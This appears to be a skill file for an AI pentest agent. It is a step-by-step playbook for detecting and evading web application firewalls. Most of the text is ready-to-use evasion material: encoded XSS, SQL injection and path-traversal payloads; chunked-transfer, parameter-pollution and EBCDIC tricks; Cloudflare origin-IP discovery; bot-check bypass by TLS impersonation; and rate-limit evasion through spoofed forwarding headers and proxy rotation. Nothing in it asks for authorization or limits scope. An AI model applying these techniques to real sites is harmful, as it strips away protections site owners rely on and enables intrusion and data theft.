---
name: waf-evasion
author: Bulletdev
description: WAF detection, fingerprinting and evasion techniques (double encoding, case mutation, chunked transfer, unicode normalization, comment injection, HPP) with validated bypass methods from AnarCry knowledge base.
---

# WAF Evasion

Detect, fingerprint and bypass Web Application Firewalls to test the real security posture of a protected application. WAF evasion is not an attack - it is the technique required to reach and test the application behind the protection layer.

> **Deep reference:** `references/waf_evasion.md` and `references/http_fuzzing.md` contain full detection logic, CVE examples and fuzzing methodology.

---

## When to Use This Skill

- Target responds with 403/406/429 to standard injection probes
- Response headers contain WAF signatures (`cf-ray`, `x-sucuri-id`, `x-akamai-transformed`, `x-cdn`, `x-protected-by`)
- Response body contains block patterns ("blocked", "access denied", "attention required", "request blocked", "web application firewall", "security policy")
- JS challenge pages appear (Cloudflare Managed Challenge, Vercel Security Checkpoint)
- Scanner coverage is zero or abnormally low on a target that likely has vulnerabilities

---

## Phase 1 - WAF Detection and Fingerprinting

### Header-Based Detection

Check response headers for WAF signatures:

| Header | Indicates |
|--------|-----------|
| `Server: cloudflare` | Cloudflare |
| `cf-ray: *` | Cloudflare |
| `Server: AkamaiGHost` | Akamai |
| `x-akamai-transformed` | Akamai |
| `x-sucuri-id` | Sucuri |
| `Server: Sucuri/Cloudproxy` | Sucuri |
| `x-cdn: Incapsula` | Imperva |
| `Server: awselb/2.0` | AWS ALB (may front AWS WAF) |
| `x-amzn-waf-action` | AWS WAF |
| `x-protected-by` | Various |

**Regex for broad detection:**

```text
cloudflare|akamai|incapsula|sucuri|ddos-guard|awselb|imperva|f5|barracuda
```

### Status Code Analysis

| Code | Meaning |
|------|---------|
| 403 + block body | WAF denied the request |
| 406 | Payload rejected by policy |
| 429 | Rate limiting active |
| 503 + challenge page | JS challenge (bot verification) |

### JS Challenge Detection

- **Cloudflare Managed Challenge:** `cf-mitigated: challenge` header, body contains `cf_chl_opt` or `cf-challenge-`
- **Cloudflare Bot Fight Mode:** 403/503 with verification timer page
- **Vercel Security Checkpoint:** `x-vercel-mitigated: challenge` header, body contains "Vercel Security Checkpoint"

### Confirm Block Behavior

Send a known-bad payload to establish the baseline block response:

```sql
GET /search?q=<script>alert(1)</script> HTTP/1.1
GET /search?q=' OR 1=1-- HTTP/1.1
GET /search?q=../../etc/passwd HTTP/1.1
```

Record the status code, response size and body pattern for the blocked state. All subsequent evasion attempts compare against this baseline.

---

## Phase 2 - Evasion Strategies

Apply strategies in order. After each attempt, verify: (1) the request was not blocked, and (2) the application actually processed the transformed payload. A bypass that passes the WAF but is not interpreted by the app is useless.

### Strategy 1 - Double Encoding

WAFs decode URL-encoding once; the application decodes again:

```html
# Original payload
<script>alert(1)</script>

# Single URL encode (WAF decodes and blocks)
%3Cscript%3Ealert(1)%3C/script%3E

# Double encode (WAF decodes to %3C, app decodes to <)
%253Cscript%253Ealert(1)%253C%252Fscript%253E
```

For SQL injection:

```sql
# Single encode
' OR 1=1--  ->  %27%20OR%201%3D1--

# Double encode
%2527%2520OR%25201%253D1--
```

For path traversal:

```text
..%252f..%252fetc%252fpasswd
%252e%252e%252f%252e%252e%252fetc%252fpasswd
```

### Strategy 2 - Case Mutation

Browsers and SQL parsers are case-insensitive. WAF signature rules often are not:

```sql
# XSS
<ScRiPt>alert(1)</sCrIpT>
<iMg SrC=x OnErRoR=alert(1)>
<sVg OnLoAd=alert(1)>

# SQLi
sElEcT * fRoM users
UnIoN SeLeCt NULL,NULL,NULL
```

### Strategy 3 - Unicode Fullwidth Characters

ASCII characters mapped to fullwidth Unicode (U+FF00 range):

```html
# Standard <  = U+003C
# Fullwidth < = U+FF1C

<script>  ->  ＜script＞
```

Works when the application normalizes Unicode before processing but the WAF does not. Effective against many cloud WAFs.

### Strategy 4 - Null Byte Injection

Insert null bytes to terminate WAF string parsing while the application ignores them:

```html
%00<script>alert(1)</script>
file%00.jpg  (bypass extension checks)
```

### Strategy 5 - Comment Injection (SQL)

Break SQL keywords with inline comments so the WAF regex does not match:

```text
UN/**/ION SEL/**/ECT
UN/**/ION+SEL/**/ECT+1,2,3--
/*!50000UNION*/+/*!50000SELECT*/+1,2,3
```

MySQL version-conditional comments (`/*!50000 ... */`) execute on MySQL >= 5.0 but look like comments to the WAF.

### Strategy 6 - Chunked Transfer Encoding

Split the payload across HTTP chunks so the WAF inspects each fragment in isolation:

```http
Transfer-Encoding: chunked

3
<sc
4
ript
1
>
9
alert(1)
a
</script>
0

```

The application reassembles the full body. Many WAFs do not reassemble before inspection.

### Strategy 7 - HTTP Parameter Pollution (HPP)

Duplicate parameters - the WAF inspects the first value, the application uses the last (or concatenates):

```html
?q=safe&q=<script>alert(1)</script>
```

Backend behavior varies:

- **PHP** uses the last value
- **ASP.NET** concatenates with comma
- **Java (Spring)** uses the first by default
- **Python (Flask)** uses the first

### Strategy 8 - Content-Type Switching

WAF inspects one content type but the application accepts another:

```http
# WAF expects form-urlencoded, switch to JSON
Content-Type: application/json
{"q": "<script>alert(1)</script>"}

# Or multipart
Content-Type: multipart/form-data; boundary=----X
------X
Content-Disposition: form-data; name="q"

<script>alert(1)</script>
------X--
```

### Strategy 9 - EBCDIC Charset

POST with charset=ibm500 header. The WAF expects ASCII/UTF-8, the application decodes EBCDIC:

```http
Content-Type: application/x-www-form-urlencoded; charset=ibm500
```

The body is encoded in IBM EBCDIC code page 500. Limited to POST requests.

### Strategy 10 - JavaScript Encoding Tricks

Avoid string literals that WAFs match:

```javascript
// fromCharCode - no angle brackets or quotes
String.fromCharCode(60,115,99,114,105,112,116,62,97,108,101,114,116,40,49,41)

// eval + atob (base64)
eval(atob('YWxlcnQoMSk='))

// Template literals
`${alert(1)}`

// Constructor
[].constructor.constructor('alert(1)')()
```

### Strategy 11 - Nested/Recursive Tags

Exploit single-pass sanitization that removes bad tags once:

```html
<!-- Filter removes <script> once, leaving a valid tag -->
<scrip<script>t>alert(1)</scrip</script>t>

<!-- Double img -->
<im<img>g src=x onerror=alert(1)>
```

---

## Phase 3 - WAF-Specific Bypasses

### Cloudflare

**Most common WAF encountered.** Cloudflare operates as reverse proxy - all traffic routes through their edge.

**Origin IP Discovery (complete bypass):**

1. **Historical DNS** - SecurityTrails, ViewDNS.info, DNS Dumpster for A/AAAA records predating Cloudflare migration
2. **Subdomains** - `mail.target.com`, `ftp.target.com`, `staging.target.com` may point directly to origin
3. **Email headers** - trigger an email from the target (contact form), inspect `Received:` headers for mail server IPs (often same infrastructure)
4. **SSL certificates** - search Censys/Shodan for the domain's certificate on non-Cloudflare IPs
5. **IPv6** - domain may have AAAA record pointing to origin while A record uses Cloudflare

**Rule evasion:**

- Cloudflare WAF is based on OWASP CRS with custom rules
- Paranoia level varies by plan (Free/Pro/Business/Enterprise)
- Double encoding and unicode fullwidth are most effective
- Content-Type switching (JSON body) often bypasses form-focused rules

**Bot Fight Mode bypass:**

- TLS fingerprint (JA3/JA4) distinguishes automation from real browsers
- Use TLS fingerprint impersonation (curl-impersonate, impersonator-okhttp)
- Headless browser with stealth patches (playwright-extra, puppeteer-extra-plugin-stealth)

**Rate limiting:**

- Per IP/session - rotate IPs via proxy pool
- Respect `Retry-After` header
- Implement exponential backoff
- Distribute requests across time windows

### AWS WAF

- Operates at ALB/CloudFront level
- Rules are regex-based, similar to ModSecurity CRS
- **Effective evasion:** double encoding, case mutation, chunked transfer
- JSON body inspection is often incomplete - test with nested JSON structures
- Custom rules are per-account; default AWS Managed Rules have known gaps for unicode payloads

### Akamai (Kona Site Defender)

- Heavy behavioral analysis and bot scoring
- **Detection:** `x-akamai-transformed` header, `AkamaiGHost` server
- **Evasion:** EBCDIC charset trick is most effective against Akamai
- HPP works well because Akamai inspects the first parameter instance
- Slower to update rules than Cloudflare - older bypass techniques may still work

### ModSecurity (OWASP CRS)

- Open source, runs on Apache/Nginx
- Paranoia Level 1-4 controls sensitivity
- **PL1** (default): basic protection, easy to bypass with case mutation
- **PL2**: catches more variants, double encoding needed
- **PL3**: anomaly scoring active, combine multiple techniques
- **PL4**: very strict, may require chunked transfer + unicode
- **Key weakness:** CRS rules are public - test locally against the same ruleset version

### Imperva (Incapsula)

- Cloud WAF with machine learning component
- **Detection:** `x-cdn: Incapsula`, `incap_ses_*` cookies
- **Evasion:** content-type switching and multipart boundary manipulation are most effective
- ML component makes behavioral patterns important - vary request timing and ordering

---

## Phase 4 - Fuzzing Through WAF

When a working evasion strategy is found, apply it systematically to fuzzing:

### Fuzzing Modes

| Mode | Description | Use Case |
|------|-------------|----------|
| **Sniper** | One position at a time, one wordlist | Test each parameter individually |
| **Battering Ram** | Same payload in all positions | Values that must match across fields |
| **Pitchfork** | Different wordlists in parallel (zip) | Correlated pairs (user:pass) |
| **Cluster Bomb** | Cartesian product of all wordlists | Brute-force combinations |

### Key Wordlists

```text
# Injection detection
xss.txt, sqli-time-based.txt, command-injection.txt, ssti-payloads.txt

# Path/file discovery
common.txt, directory-list-2.3-medium.txt, raft-large-files.txt

# Auth
default-credentials.txt, top-passwords-10000.txt

# Parameters
burp-parameter-names.txt, common-api-params.txt
```

### Response Analysis

Filter fuzzing results for anomalies:

- **Status code** different from baseline
- **Response size** significantly different (not just timestamp variation)
- **Response time** abnormal (potential time-based injection)
- **Error patterns** in body: stack traces, SQL errors, template errors

### Rate Limit Bypass During Fuzzing

```http
# Header rotation
X-Forwarded-For: {random_ip}
X-Real-IP: {random_ip}
X-Originating-IP: {random_ip}
X-Client-IP: {random_ip}
True-Client-IP: {random_ip}

# Method variation (some rate limiters count per-method)
# Alternate GET/POST for the same endpoint

# Case variation in paths (some rate limiters use exact path match)
/api/login vs /Api/Login vs /API/LOGIN
```

---

## Validation Checklist

After finding a successful evasion:

1. **Confirm not blocked** - response status is not 403/406/429 and body does not contain block patterns
2. **Confirm payload processed** - the transformed payload is interpreted by the application (reflected in response, SQL error triggered, file read, etc.)
3. **Test per category** - an evasion for XSS may not work for SQLi; test each vulnerability type independently
4. **Record strategy** - document which evasion technique works for which WAF and vulnerability type
5. **Check all vectors** - verify evasion covers query string, POST body (form, JSON, multipart), headers and cookies
6. **Monitor for adaptive blocking** - some WAFs learn and may start blocking a technique after repeated use

---

## False Negative Indicators

Signs that the WAF is NOT effectively blocking:

- Raw payload (`<script>alert(1)</script>`) returns 200 with payload reflected - WAF may be in monitor-only mode
- WAF blocks `<script>` but accepts `<img onerror>` or `<svg onload>` - incomplete rule coverage
- GET blocked but POST accepted - rules applied only to query string
- JSON body payloads not inspected while form-data payloads are blocked
- Simple double-encode or case mutation passes - indicates rules without input normalization
- Header injection not covered (Host, X-Forwarded-For, Referer not inspected)
